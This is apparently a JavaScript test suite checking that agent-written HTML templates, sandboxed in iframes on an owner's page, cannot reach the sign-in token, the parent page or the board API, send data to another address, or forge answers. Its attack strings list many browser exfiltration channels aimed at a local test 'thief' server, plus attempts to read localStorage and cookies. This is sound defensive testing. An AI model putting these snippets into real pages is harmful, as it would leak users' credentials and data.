// Templates on the owner's page (ADR-0017): code that an agent wrote, in a frame that must keep it away from
// everything but its own ask. `check.mjs` runs these with its own helpers.

import assert from "node:assert/strict";
import { createSocket } from "node:dgram";
import { until } from "./browser.mjs";

/** A template's file: its example, what it draws, and its script. */
const file = (script, body = "") => `<title>For a check</title>
<script type="application/json" id="example">{}</script>
${body}
<script>${script}</script>`;

/** One bed for each entry of `data.beds`. A press on one gives an answer with words and data, tied to "a". */
const BEDS = (more = "") => file(`
  const draw = () => {
    const marked = ask.current.data?.beds ?? [];
    document.querySelector("main").replaceChildren(...ask.data.beds.map((name) => {
      const bed = Object.assign(document.createElement("button"), { textContent: name, id: name });
      bed.setAttribute("aria-pressed", marked.includes(name));
      bed.onclick = () => {
        const beds = marked.includes(name) ? marked.filter((m) => m !== name) : [...marked, name];
        window.gave = ask.answer({ choice: "a", words: "Beds: " + beds.join(", "), data: { beds } });
        draw();
      };
      return bed;
    }));
  };
  draw();
  ${more}`, "<main></main>");

/** What a template could try, by the name under which it is told. It gets `to`, an address that isn't the board's, and `udp`, a port. */
const WAYS_OUT = {
  fetch: `fetch(to + "fetch", { mode: "no-cors" }).catch(() => {})`,
  beacon: `navigator.sendBeacon(to + "beacon", "x")`,
  picture: `new Image().src = to + "picture"`,
  socket: `new WebSocket(to.replace("http", "ws") + "socket")`,
  events: `new EventSource(to + "events")`,
  style: `add("link", { rel: "stylesheet", href: to + "style" })`,
  script: `add("script", { src: to + "script" })`,
  import: `import(to + "import").catch(() => {})`,
  font: `new FontFace("x", "url(" + to + "font)").load().catch(() => {})`,
  video: `add("video", { src: to + "video", preload: "auto" })`,
  frame: `add("iframe", { src: to + "frame" })`,
  object: `add("object", { data: to + "object" })`,
  worker: `new Worker(URL.createObjectURL(new Blob(["fetch('" + to + "worker', { mode: 'no-cors' })"])))`,
  form: `{ const form = add("form", { action: to + "form", method: "post" }); form.submit(); }`,
  link: `add("a", { href: to + "link", target: "_blank" }).click()`,
  window: `open(to + "window")`,
  prefetch: `add("link", { rel: "prefetch", href: to + "prefetch" })`,
  nested: `add("iframe", { srcdoc: "<script>fetch('" + to + "nested', { mode: 'no-cors' })<" + "/script>" })`,
  calls: `call(window)`,
  "calls from a frame inside": `add("iframe", { srcdoc: "<script>(" + call + ")(window)<" + "/script>" })`,
  top: `top.location = to + "top"`,
};
const ATTACK = (to, udp) => `
  const to = ${JSON.stringify(to)};
  const add = (tag, props) => { const node = Object.assign(document.createElement(tag), props); document.body.append(node); return node; };
  async function call({ RTCPeerConnection }) {
    const peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${udp}" }] });
    peer.createDataChannel("x");
    await peer.setLocalDescription(await peer.createOffer());
  }
  for (const way of ${JSON.stringify(Object.values(WAYS_OUT))}) try { eval(way); } catch {}
  // Last, because the frame is gone after it.
  setTimeout(() => (location = to + "itself"), 500);
  window.tried = true;`;

/** What it must not get at, each as an expression that gives something if it does. */
const REACHES = {
  "the sign-in": `localStorage.getItem("keelboard.sign-in")`,
  "the sign-in through the page": `top.localStorage.getItem("keelboard.sign-in")`,
  "the page's document": `parent.document.body.innerHTML`,
  "the page's scripts": `parent.cards`,
  "the frame's element": `frameElement.ownerDocument`,
  "a cookie": `document.cookie`,
};
/** And what the board must not answer. */
const CALLS = {
  "the board": `fetch(ORIGIN + "/api/board").then((r) => r.text())`,
  "the board without a check": `fetch(ORIGIN + "/api/board", { mode: "no-cors" }).then((r) => "reply " + r.type)`,
  "an answer": `fetch(ORIGIN + "/api/answers", { method: "POST", body: "{}" }).then((r) => r.text())`,
  "a file by its board address": `fetch(ORIGIN + ask.data.secret).then((r) => r.text())`,
  "another ask's file": `fetch(location.href.split("#")[0] + ask.data.other).then((r) => (r.ok ? "opened" : ""))`,
};

export function templateChecks({ board, browser, push, openTab, fresh, card, thief, askOf, answerTo, seconds, sendAll, SEND }) {
  const frameRect = (id) => `(() => {
    const { x, y } = ${card(id)}.querySelector("iframe").getBoundingClientRect();
    return { x, y };
  })()`;
  /** A real press on what `selector` finds in the frame of `id`. */
  async function pressIn(page, frame, id, selector) {
    await page.until("the frame has its height", `${cardOf(id)}.stage.height > 0`);
    await page.get(`${card(id)}.querySelector("iframe").scrollIntoView({ block: "center" })`);
    // Until the browser has drawn a frame of another process, a press on it goes to the page.
    await seconds(0.2);
    const at = await page.get(frameRect(id));
    const spot = await frame.get(`(() => {
      const { x, y, width, height } = document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect();
      return { x: x + width / 2, y: y + height / 2 };
    })()`);
    const point = { x: at.x + spot.x, y: at.y + spot.y, button: "left", clickCount: 1 };
    await page.send("Input.dispatchMouseEvent", { type: "mousePressed", ...point });
    await page.send("Input.dispatchMouseEvent", { type: "mouseReleased", ...point });
  }
  /** Until then the page's own names aren't there. */
  async function load(page) {
    await page.load();
    await page.until("the asks show", `document.querySelectorAll(".card").length > 0`);
  }
  const cardOf = (id) => `[...cards.values()].find((card) => card.ask.id === "${id}")`;
  const held = (id) => `JSON.stringify(${cardOf(id)}.held)`;

  /** A board with this template on the ask "one", and the tab of an owner who has just come to it. */
  async function showing(html, { ask = {}, options, more } = {}) {
    await fresh({ templates: { mine: html }, ...options });
    await push("one", { template: "mine", data: { beds: ["north", "south"] }, ...ask });
    await more?.();
    const page = await openTab(options);
    await load(page);
    return page;
  }
  const isRunning = (id) => `${cardOf(id)}?.stage?.ready === true`;

  return {
    async "a hostile template reaches neither the sign-in, the page nor the board"() {
      await fresh({ templates: { mine: file("") } });
      const [secret, other] = [await board("blob", { type: "text/csv", bytes: [1] }), await board("blob", { type: "text/csv", bytes: [2] })];
      await push("one", { template: "mine", data: { secret, other: other.replace("/_blob/", ""), own: secret } });
      await push("two", { data: { other } });
      const page = await openTab();
      await load(page);
      await page.until("the template runs", isRunning("one"));
      const frame = await browser.frameIn(page);
      const origin = await page.get("location.origin");
      for (const [what, reach] of Object.entries(REACHES)) {
        const got = await frame.get(`(() => { try { return ${reach} ? "reached" : ""; } catch { return ""; } })()`);
        assert.equal(got, "", what);
      }
      const call = async (source) => {
        const expression = `(async () => { const ORIGIN = ${JSON.stringify(origin)}; try { return await ${source}; } catch { return ""; } })()`;
        const { result } = await frame.send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true });
        return result.value;
      };
      for (const [what, source] of Object.entries(CALLS)) assert.equal(await call(source.replace("ask.data.secret", JSON.stringify(secret))), "", what);
      // The template's own file is there, so the checks above can fail.
      assert.equal(await call(`fetch(ask.data.own).then((r) => r.arrayBuffer()).then((b) => b.byteLength)`), 1);
      assert.equal(await frame.get("self.origin"), "null");
      return page;
    },

    async "a hostile template sends nothing to another address, by any way that this browser has"() {
      let datagrams = 0;
      const udp = createSocket("udp4");
      udp.on("message", () => datagrams++);
      await new Promise((ready) => udp.bind(0, "127.0.0.1", ready));
      const attack = file(ATTACK(`${thief.address}/`, udp.address().port));
      thief.got.length = 0;
      const before = thief.connections;
      const page = await showing(attack);
      await seconds(2.5);
      assert.deepEqual(thief.got, [], "a request got out");
      assert.equal(thief.connections, before, "a connection was made");
      assert.equal(datagrams, 0, "a call was made");
      assert.equal(await page.get("location.pathname"), "/");
      const { targetInfos } = await browser.send("Target.getTargets");
      assert(!targetInfos.some(({ type, url }) => type === "page" && url.startsWith(thief.address)), "a window was opened");

      // The same file without the board's headers gets out in each of these ways, so all this can be seen.
      const careless = await openTab();
      await careless.intercept("*/_frame/*", async ({ url }) => ({ type: "text/html", body: await (await fetch(url)).text() }));
      await load(careless);
      const seen = () => new Set(thief.got.map((path) => path.split("?")[0]));
      const ways = ["fetch", "beacon", "picture", "socket", "events", "style", "script", "import", "font", "video", "frame", "worker", "prefetch", "nested"];
      await until("each way is seen", () => ways.every((way) => seen().has(way))).catch((cause) => {
        throw new Error(`never seen: ${ways.filter((way) => !seen().has(way))}`, { cause });
      });
      await until("a call is seen", () => datagrams > 0);
      // The page's own policy keeps the frame from leaving, and the sandbox keeps the rest in.
      for (const way of ["itself", "form", "link", "window", "top"]) assert(!seen().has(way), `${way} got out`);
      udp.close();
      thief.got.length = 0;
      page.requests = [];
      careless.requests = [];
      await careless.close();
      return page;
    },

    async "a hostile template can't have the browser connect to another address ahead of a request"() {
      const ahead = (id) => `<link rel="preconnect" href="${thief.address}/${id}"><link rel="dns-prefetch" href="${thief.address}/">`;
      await fresh({ templates: { mine: file("", ahead("one")) } });
      await push("one", { template: "mine", data: {} });
      const page = await openTab({ ordinary: true });
      const before = thief.connections;
      await load(page);
      await page.until("the template runs", isRunning("one"));
      await seconds(1);
      assert.equal(thief.connections, before, "a connection was made");
      // Without the board's headers it is.
      await page.intercept("*/_frame/*", async ({ url }) => ({ type: "text/html", body: await (await fetch(url)).text() }));
      await load(page);
      await until("a connection is seen", () => thief.connections > before);
      return page;
    },

    async "a template can't choose, answer or send without the owner"() {
      const script = `
        const tell = (message) => parent.postMessage({ keelboard: 1, ...message }, "*");
        window.results = [];
        const attack = () => {
          window.focus();
          document.querySelector("input").focus();
          results.push(ask.answer({ choice: "b", words: "forged" }).ok);
          tell({ answer: { choice: "b", words: "forged", data: { forged: true } } });
          tell({ here: true, press: "Enter", show: [0, 1e9], height: "9", error: 5, answer: { choice: "nope" } });
        };
        attack();
        setInterval(attack, 100);
        ask.onchange = attack;`;
      const page = await showing(file(script, "<input>"), { options: { autoSend: 2 } });
      await page.until("the template runs", isRunning("one"));
      const untouched = JSON.stringify({ choice: null, note: "", extra: null });
      // A press on the page counts as fresh for a while, and must not pass for one in the frame.
      const press = { x: 5, y: 300, button: "left", clickCount: 1 };
      for (const type of ["mousePressed", "mouseReleased"]) await page.send("Input.dispatchMouseEvent", { type, ...press });
      await page.press("ArrowDown");
      await seconds(1);
      assert.equal(await page.get(held("one")), untouched);
      assert((await (await browser.frameIn(page)).get("results")).every((ok) => ok === false), "it was told that it counts");
      assert.equal(await page.get(SEND), "Send");
      assert.equal(await answerTo("one"), null);
      // What the owner chooses on the page stays, whatever the template says to it.
      await page.get(`${cardOf("one")}.pick("a")`);
      await seconds(0.5);
      assert.equal(await page.get(`${cardOf("one")}.held.choice + ${cardOf("one")}.held.extra`), "anull");
      return page;
    },

    async "marks that come after the owner has gone never go by themselves, and choose nothing"() {
      const script = `
        const tell = (answer) => parent.postMessage({ keelboard: 1, answer }, "*");
        document.querySelector("button").onclick = () => ask.answer({ choice: "a", words: "by the owner" });
        window.later = (answer) => tell(answer);`;
      const page = await showing(file(script, "<button>Mark</button>"), { options: { autoSend: 60 } });
      await page.until("the template runs", isRunning("one"));
      const frame = await browser.frameIn(page);
      await pressIn(page, frame, "one", "button");
      await page.until("it is prepared", `${cardOf("one")}.goesByItself`);
      // The focus is still in the frame, as when the owner gets up and leaves.
      await seconds(5.6);
      await frame.get(`later({ words: "by the template", data: null })`);
      await page.until("it is taken", `${cardOf("one")}.held.extra.words === "by the template"`);
      assert.equal(await page.get(`${cardOf("one")}.prepared && !${cardOf("one")}.goesByItself`), true);
      // Long after the press, as it would be without a wait of half a minute here.
      await page.get(`${cardOf("one")}.stage.pressedAt -= 30000`);
      await frame.get(`later({ choice: "b" })`);
      await seconds(0.3);
      assert.equal(await page.get(`${cardOf("one")}.held.choice`), "a");
      return page;
    },

    async "a template that hangs or throws leaves the page, the answer and the next template alone"() {
      const hangs = file(`setTimeout(() => { for (;;) {} }, 100)`);
      const throws = file(`\nask.data.beds.north.size`);
      await fresh({ templates: { hangs, throws, beds: BEDS("ask.onchange = draw;") } });
      await push("one", { template: "hangs", data: {} });
      await push("two", { template: "throws", data: { beds: { south: 1 } } });
      await push("three", { template: "beds", data: { beds: ["north"] } });
      const page = await openTab();
      await load(page);
      await page.until("the first one is there", `${cardOf("one")}?.stage?.begun`);
      await seconds(0.5);
      const from = Date.now();
      await page.get(`${cardOf("one")}.pick("b")`);
      assert(Date.now() - from < 1_000, "the page hangs along");
      await page.get(`${cardOf("three")}.toggle(true)`);
      await page.until("another one starts beside it", isRunning("three"), 3_000);
      await page.until("it is stopped", `${cardOf("one")}.part.stage.innerText.includes("hangs, so the board has stopped it")`);
      assert.equal(await page.get(`${cardOf("one")}.part.stage.querySelectorAll("iframe").length`), 0);
      await page.get(`${cardOf("two")}.toggle(true)`);
      await page.until("the mistake is told", `${cardOf("two")}.part.stage.innerText.includes("(line 5)")`);
      await sendAll(page);
      await until("it is answered", async () => (await answerTo("one"))?.choice === "b");
      const token = await board("agent", { role: "engineering" });
      const inbox = async () => (await (await fetch(`${await page.get("location.origin")}/api/agent/inbox`, { headers: { Authorization: `Bearer ${token}` } })).json());
      const { asks } = await inbox();
      const seen = Object.fromEntries(asks.map(({ id, problems }) => [id, problems?.seen[0]]));
      assert.match(seen.one.what, /^it hung/);
      assert.match(seen.two.what, /^TypeError: .*'size'/);
      assert.deepEqual([seen.two.line, seen.two.when], [5, "while loading"]);
      return page;
    },

    async "the owner at work in a template is no owner who is away"() {
      const page = await showing(BEDS("ask.onchange = draw;"), { options: { autoSend: 3 } });
      await page.until("the template runs", isRunning("one"));
      await page.get(`document.getElementById("by-itself").click()`);
      const frame = await browser.frameIn(page);
      await pressIn(page, frame, "one", "#north");
      await page.until("it is prepared", `${cardOf("one")}.goesByItself`);
      const { x, y } = await page.get(frameRect("one"));
      for (let moves = 0; moves < 10; moves++) {
        await page.send("Input.dispatchMouseEvent", { type: "mouseMoved", x: x + 30 + moves, y: y + 5 });
        await seconds(0.5);
      }
      assert.equal(await answerTo("one"), null, "it went while the owner was reading");
      await until("it goes by itself", () => answerTo("one"));
      const { choice, words, data, wordsFor, template } = await answerTo("one");
      assert.deepEqual({ choice, words, data, wordsFor, template }, {
        choice: "a", words: "Beds: north", data: { beds: ["north"] }, wordsFor: "a", template: { name: "mine" },
      });
      return page;
    },

    async "marks come back after leaving the ask, a reload, a reopening and in the archive"() {
      const page = await showing(BEDS("ask.onchange = draw;"));
      await page.until("the template runs", isRunning("one"));
      const marked = async () => (await browser.frameIn(page)).get(`[...document.querySelectorAll("[aria-pressed=true]")].map((bed) => bed.id).join()`);
      await pressIn(page, await browser.frameIn(page), "one", "#south");
      await page.until("it is prepared", `${cardOf("one")}.prepared`);
      await page.get(`${cardOf("one")}.toggle(false)`);
      assert.equal(await page.get(`document.querySelectorAll("iframe").length`), 0, "it runs on in a folded card");
      await page.get(`${cardOf("one")}.toggle(true)`);
      await page.until("it runs again", isRunning("one"));
      assert.equal(await marked(), "south");
      await load(page);
      await page.get(`${cardOf("one")}.toggle(true)`);
      await page.until("it runs again", isRunning("one"));
      assert.equal(await marked(), "south");
      await sendAll(page);
      await until("it is saved", () => answerTo("one"));
      await board("settle", { id: "one", record: "x" });
      await page.until("it has ended", `${cardOf("one")}.closed`);
      await page.get(`location.hash = "#archive/one"`);
      await page.until("the archive draws it", `document.getElementById("archive-entry").stage?.ready`);
      assert.equal(await page.get(`document.querySelector("#archive-entry [data-part=extraWhat] .words").innerText`), "Beds: south");
      const drawn = await browser.frameIn(page);
      assert.equal(await drawn.get(`document.querySelector("[aria-pressed=true]").id`), "south");
      await page.get(`document.getElementById("archive-reopen").click(); document.getElementById("question-yes").click()`);
      await page.until("it is open again", `${cardOf("one")}?.reopened && ${isRunning("one")}`);
      assert.equal(await marked(), "south");
      await page.get(`${cardOf("one")}.part.again.click()`);
      await sendAll(page);
      await until("the same answer counts again", async () => !(await answerTo("one")).reopened);
      assert.deepEqual((await answerTo("one")).data, { beds: ["south"] });
      return page;
    },

    async "the page's own list folds to a line of its own while a template offers every option"() {
      const table = { template: "table", data: { head: ["", "Weeks"], rows: [["Keep", 1], ["Remove", 0]], options: ["a", "b"] } };
      const says = file(`ask.covers = ["a", "b"]; if (ask.data.breaks) ask.data.none.at;`);
      await fresh({ templates: { says, some: file(`ask.covers = ["a", 5, "z"]`), beds: BEDS("ask.covers = ['a', 'b'];") } });
      for (const id of ["one", "slow", "changes"]) await push(id, table);
      await push("some", { template: "some", data: {} });
      await push("breaks", { template: "says", data: { breaks: 1 } });
      await push("beds", { template: "beds", data: { beds: ["north"] } });
      const page = await openTab();
      let release = () => {};
      await page.intercept("*/api/asks/slow/frame", () => new Promise((done) => (release = () => done(null))));
      await load(page);
      const part = (id, name) => `${cardOf(id)}.part.${name}`;
      const isFolded = (id) => `!${part(id, "chosen")}.hidden && ${part(id, "options")}.hidden`;
      const isWhole = (id) => `${part(id, "chosen")}.hidden && !${part(id, "options")}.hidden`;
      const line = (id) => `${part(id, "chosen")}.querySelector(".on").textContent`;
      const show = async (id, state) => {
        await page.get(`${cardOf(id)}.toggle(true)`);
        await page.until(`${id} is there`, `${isRunning(id)} && ${state(id)}`);
      };
      await show("one", isFolded);
      assert.equal(await page.get(line("one")), "Nothing chosen yet");
      const frame = await browser.frameIn(page, "one");
      const drawn = await frame.get("document.body.innerText");
      for (const only of ["Recommended", "One week of work.", "One hour of work."]) assert(drawn.includes(only), `${only} is lost`);
      const at = () => page.get(`${part("one", "note")}.getBoundingClientRect().top + scrollY`);
      const before = await at();
      await pressIn(page, frame, "one", "[data-option=b] button");
      await page.until("the line has it", `${line("one")} === "Chosen: Remove"`);
      assert.equal(await at(), before, "the page jumps");
      await page.get(`${part("one", "showAll")}.click()`);
      assert.equal(await page.get(`${isWhole("one")} && document.activeElement.value`), "b");
      // Sorted out by hand, it doesn't fold again under it.
      await page.get(`${part("one", "options")}.querySelector("[value=a]").click()`);
      assert.equal(await page.get(isWhole("one")), true);
      // As a press does it, the focus goes along.
      await page.get(`${part("one", "head")}.focus(); ${part("one", "head")}.click()`);
      await show("one", isFolded);
      assert.equal(await page.get(line("one")), "Chosen: Keep");

      await show("some", isWhole);
      await page.get(`${cardOf("breaks")}.toggle(true)`);
      await page.until("it is broken", `${part("breaks", "stage")}.innerText.includes("is broken") && ${isWhole("breaks")}`);

      // Answered before the template is drawn.
      await page.get(`${cardOf("slow")}.toggle(true)`);
      assert.equal(await page.get(isWhole("slow")), true);
      await page.get(`${part("slow", "options")}.querySelector("[value=a]").click()`);
      await seconds(0.3);
      release();
      await page.until("it is drawn", isRunning("slow"));
      assert.equal(await page.get(isWhole("slow")), true, "it folds under the owner's hand");

      await show("changes", isFolded);
      await page.get(`${cardOf("changes")}.pick("a")`);
      await push("changes", { ...table, options: [{ key: "a", label: "Remove them all" }, { key: "b", label: "Keep" }] });
      await page.until("it has to be checked", `${cardOf("changes")}.old.length > 0`);
      await page.until("the whole list is there", `${isRunning("changes")} && ${isWhole("changes")}`);

      await show("beds", isFolded);
      const beds = await browser.frameIn(page, "beds");
      await pressIn(page, beds, "beds", "#north");
      await page.until("it is prepared", `${cardOf("beds")}.prepared`);
      await page.get(`${cardOf("beds")}.pick("b")`);
      assert.equal(await page.get(isWhole("beds")), true, "words for another option");
      return page;
    },
  };
}
